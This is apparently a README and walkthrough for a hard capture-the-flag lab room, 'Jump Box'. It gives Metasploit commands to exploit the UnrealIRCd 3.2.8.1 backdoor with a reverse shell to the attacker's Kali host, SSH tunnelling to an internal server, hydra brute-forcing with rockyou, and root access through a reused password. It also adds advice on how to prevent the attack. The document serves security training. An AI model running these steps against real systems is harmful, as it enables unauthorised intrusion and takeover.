# Jump Box

A **network** room (Hard). Orros Logistics runs an old relay server that faces the network, and a second server, the vault, that only the relay can reach. The relay still runs software with a famous hole. The vault holds what matters.

Get onto the relay, use it to reach the vault, and take the vault from the inside.

## How the room works

Two machines. The **relay** (reachable from Kali) runs a website (80), SSH (22) and UnrealIRCd 3.2.8.1 (6667) with the backdoor — a Metasploit foothold. The foothold's shell reads a hand-over note that gives the relay's SSH password and points at the **vault**. The vault is on an internal network only the relay can reach, so you tunnel to it through the relay (`ssh -L`) and brute-force its SSH with `hydra`. The admin reuses one password everywhere, so the relay's password is also the vault's root password. Passwords and flags are new in every lab (the reused password is fixed).

## Walkthrough (spoilers)

### On the relay

1. Scan the relay, exploit the IRC backdoor (`kali` is your `LHOST`):

   ```bash
   nmap -sV -p- jump-box
   msfconsole -q
   use exploit/unix/irc/unreal_ircd_3281_backdoor
   set RHOSTS jump-box
   set PAYLOAD cmd/unix/reverse_python
   set LHOST kali
   run
   ```

2. In the shell, read the hand-over note:

   ```bash
   cat /home/ircd/handover.txt
   ```

   It holds the first flag, the relay's SSH password, and two hints: the vault is reachable only from the relay, and the admin reuses their password.

### Reaching the vault

3. Log in to the relay properly, then tunnel to the vault's SSH through it:

   ```bash
   ssh relay@jump-box
   # from your own Kali, in another terminal:
   ssh -L 9022:vault:22 relay@jump-box
   ```

4. Brute-force the vault's weak admin account through the tunnel, then log in:

   ```bash
   hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://127.0.0.1:9022
   ssh admin@127.0.0.1 -p 9022
   cat user.txt
   ```

   The second flag is the admin desk marker.

### Opening the vault

5. The admin reuses passwords: the relay password from the note is also root on the vault.

   ```bash
   su -
   # (password: the one from the relay note)
   cat /root/root.txt
   ```

   (Or `ssh root@127.0.0.1 -p 9022` with the same password.) The vault master key is the third flag.

## How to prevent it

Patch internet-facing software, never reuse passwords across machines, and do not treat an internal network as a wall — one foothold on the relay is enough to reach everything behind it.

## Check and build

```powershell
python tools/build.py jump-box
```

This room has no `solve.py`: it is solved with Metasploit, SSH tunnelling and `hydra` from Kali, not from the solver image. Try it from a lab's Kali.
